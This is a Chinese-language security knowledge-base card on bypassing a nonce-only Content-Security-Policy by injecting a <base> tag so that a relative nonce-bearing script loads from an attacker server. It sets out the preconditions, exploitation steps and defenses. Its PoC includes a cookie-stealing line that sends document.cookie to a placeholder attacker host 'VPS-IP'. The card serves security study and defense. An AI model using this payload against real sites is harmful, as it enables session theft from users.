---
id: web-generic-xss-csp-nonce-base-uri-relative-script
title: CSP nonce 页面未限制 base-uri：<base> 改写相对路径 script 的加载源，借用页面 nonce 执行攻击者 JS
type: scenario
domain: web
path: web/generic/xss
technique: csp-nonce-base-uri-relative-script-hijack
aliases:
- base-uri 绕过 CSP
- base 标签 CSP 绕过
- nonce CSP 绕过
- 相对路径 script 劫持
- base href 恶意脚本
tags:
- xss
- csp
- nonce
- base-uri
- base-tag
- script-src
- bypass
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V742
  verified_at: '2026-11-14T08:24:14+08:00'
  notes: 已对照原文 base-uri 小节与11张图核对：原文给出 CSP script-src 仅 nonce-test、<base href=//VPS-IP/>、<script nonce='test' src=2.js> 的利用形态及『非 nonce/self 白名单不适用』限制，卡内 PoC 与原理一致；原文该技巧为文字描述、无实际弹窗截图（故 confidence 保持 medium，未声称有实证）。已修正防御段『SRI 不适用于 nonce 场景』的错误表述（SRI integrity 可与 nonce 共存，base 改写后完整性校验会失败）。原文未标注浏览器/组件版本，不设 affected_versions；dedup 其余候选均为 CSP JSONP/上传 JS 等不同绕过（new/related），无同链。未验证点：未在浏览器复现 base-uri 链；frontmatter 无 sources/source_url（来源 xz.aliyun.com/news/11816）。
---

## 一句话结论

当 CSP 的 `script-src` 只使用 `'nonce-...'` 而不限制 `base-uri`，且页面里存在带 nonce 的相对路径 `<script src="2.js">` 时，攻击者注入一个 `<base href="//VPS-IP/">` 就能把该脚本的解析地址改到自己的服务器；浏览器仍认为脚本携带了合法 nonce 而放行，实际执行的却是攻击者服务器上的 2.js。

## 原理

- CSP 的 `script-src 'nonce-xxxxx'` 表示“带匹配 nonce 属性的脚本允许执行”，nonce 是脚本标签的属性，与脚本内容/来源解耦：只要标签上有正确 nonce，即使 `src` 指向其他地址也会被放行（这正是 nonce 机制的设计）。
- HTML 的 `<base href="...">` 定义文档中所有相对 URL 的基准；页面原本的 `<script nonce='test' src="2.js">` 在 `<base>` 之后会解析为 `//VPS-IP/2.js`，浏览器向攻击者服务器请求该脚本，并把页面提供的 nonce 一起用于 CSP 校验。
- 前提是页面在解析到该 script 之前出现攻击者注入的 `<base>`（base 需在相对地址脚本之前生效）；如果 CSP 额外设置了 `base-uri 'none'`（或 `'self'`），注入的 base 会被拒绝，链失效。
- 为什么只对 nonce 有效：如果 `script-src` 是 `'self'` 或具体域名/IP 白名单，攻击者服务器的地址不在白名单内，改 base 后脚本仍被 CSP 拦截；只有“按 nonce 放行”时，来源才不参与校验。

## 触发条件

- 页面 CSP `script-src` 使用 `'nonce-...'`（可能同时有 `default-src`），未设置 `base-uri` 或 `base-uri` 允许攻击者控制的地址。
- 页面中存在带 nonce 且 `src` 为相对路径的 `<script>` 标签。
- 攻击者拥有可注入 HTML 的 XSS 点，且注入位置在该 script 标签之前，可插入 `<base>` 标签。
- 攻击者能托管同名相对路径的恶意 JS（如 2.js）。

## 利用步骤

1. 读取页面 CSP 响应头/meta，确认 `script-src` 仅 nonce、没有 `base-uri 'none'`。
2. 查看页面脚本标签，确认存在 `<script nonce='xxxxx' src="相对路径.js">` 且注入点位于其上方。
3. 在 VPS 上按相对路径放置恶意 JS（内容可为窃取 Cookie/发起请求）。
4. 注入 `<base href="//VPS-IP/">`；页面加载后，原相对路径脚本从 VPS 拉取并因 nonce 被允许执行。
5. 观察 VPS 收到脚本请求与后续数据回传，确认利用成功。

## PoC

文章给出的环境（页面 CSP 仅 nonce，页面内有相对路径脚本）：

```html
<meta http-equiv="Content-Security-Policy" content="default-src 'self'; script-src 'nonce-test'">
<base href="//VPS-IP/">
<script nonce='test' src="2.js"></script>
```

在 VPS 的 web 根目录放置 `2.js`，内容为恶意脚本（如 `location.href='http://VPS-IP/?c='+document.cookie`）；页面加载时请求 `//VPS-IP/2.js` 并执行。

## 变体与关联

- 若页面 script-src 为 `'self'`/域名白名单，本链不成立；可转其他 CSP 绕过（白名单内 JSONP、站内可控上传 JS、CRLF 等）。
- 与 nonce 窃取类绕过（`web-generic-xss-csp-nonce-incomplete-script-duplicate-attr`）互补：一个改加载源，一个把后续合法脚本的 nonce 抢到自己标签上。
- 站内上传 JS 同源绕过见 `web-generic-xss-csp-self-uploaded-js-same-origin-script`；self-domain JSONP 绕过见 `web-generic-xss-csp-self-jsonp-callback-bypass`。

## 检测与防御

- CSP 同时设置 `base-uri 'none'`（或 `'self'`），禁用 `<base>` 对基准 URL 的改写。
- 脚本引用使用绝对路径/带域名地址，减少 base 改写影响；关键页面加 `strict-dynamic` 并配合 nonce。
- 监控响应中出现非预期 `<base>` 标签；WAF 对注入 `<base href=` 的请求告警（辅助，不是根本修复）。
- 对 nonce 外部脚本同时启用 SRI `integrity`（SRI 可与 nonce 共存，base 改写后脚本完整性不匹配即拒绝执行），并通过构建期资源固定与 CSP report 监控异常加载来源。
